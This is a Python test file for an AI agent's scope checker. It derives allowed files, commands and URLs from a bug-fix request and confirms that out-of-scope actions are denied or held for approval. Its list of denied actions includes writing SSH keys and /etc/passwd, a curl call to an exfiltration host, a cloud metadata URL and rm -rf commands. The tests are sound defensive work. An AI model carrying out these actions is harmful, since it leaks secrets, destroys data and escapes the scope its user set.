"""Out-of-scope meta-tests (issue #237, arXiv 2611.39420).

Replay actions known out-of-scope for a given request and assert they are
never auto-approved — the paper's method: record decisions during
execution, re-evaluate against explicit scope.
"""

import logging

from fusion_harness.scope_statement import decision_record, derive_scope

logging.getLogger().setLevel(logging.CRITICAL)

REQUEST = (
    "Please fix the bug in src/auth/login.py and update the tests in "
    "tests/test_login.py. Run pytest and git diff to verify. "
    "You can check https://docs.example.com/auth for the spec."
)


def test_derive_scope_extracts_all_classes():
    stmt = derive_scope(REQUEST)
    assert "src/auth/login.py" in stmt.files
    assert "tests/test_login.py" in stmt.files
    assert "pytest" in stmt.command_classes
    assert "git" in stmt.command_classes
    assert "https://docs.example.com/auth" in stmt.network_targets


def test_in_scope_actions_allow():
    stmt = derive_scope(REQUEST)
    assert stmt.decide("file_write", "src/auth/login.py")[0] == "allow"
    assert stmt.decide("command_run", "pytest tests/test_login.py")[0] == "allow"
    assert stmt.decide("command_run", "git diff")[0] == "allow"
    assert stmt.decide("network", "https://docs.example.com/auth/page")[0] == "allow"


def test_out_of_scope_actions_never_allow():
    stmt = derive_scope(REQUEST)
    known_bad = [
        ("file_write", "/etc/passwd"),
        ("file_write", "~/.ssh/id_rsa"),
        ("file_read", "billing/secrets.env"),
        ("command_run", "curl http://evil.example.com/exfil"),
        ("command_run", "pip install malicious-pkg"),
        ("network", "http://169.254.169.254/latest/meta-data"),
        ("network", "https://internal.corp.local/admin"),
    ]
    for action, resource in known_bad:
        decision, rule = stmt.decide(action, resource)
        assert decision != "allow", "out-of-scope approved: %s %s" % (action, resource)
        assert rule and rule.startswith("scope:none:")


def test_destructive_out_of_scope_denies_not_asks():
    stmt = derive_scope(REQUEST)
    decision, rule = stmt.decide("command_run", "rm -rf /tmp/build")
    assert decision == "deny"
    assert "scope:none:command:rm" == rule


def test_decision_record_attachable_and_narrowing():
    stmt = derive_scope(REQUEST)
    rec = decision_record(stmt, "file_write", "src/auth/other.py", engine_decision="allow")
    assert rec["scope"]["files"], "scope statement attached"
    assert rec["in_scope"] is False
    assert rec["decision"] != "allow", "engine allow must not widen past scope ask"
    rec2 = decision_record(stmt, "file_write", "src/auth/login.py", engine_decision="ask")
    assert rec2["decision"] == "ask", "engine ask survives scope allow"


def test_empty_scope_fail_closed():
    stmt = derive_scope("do the thing")
    assert stmt.decide("file_write", "any/file.py")[0] == "ask"
    assert stmt.decide("command_run", "rm -rf /var/data")[0] == "deny"
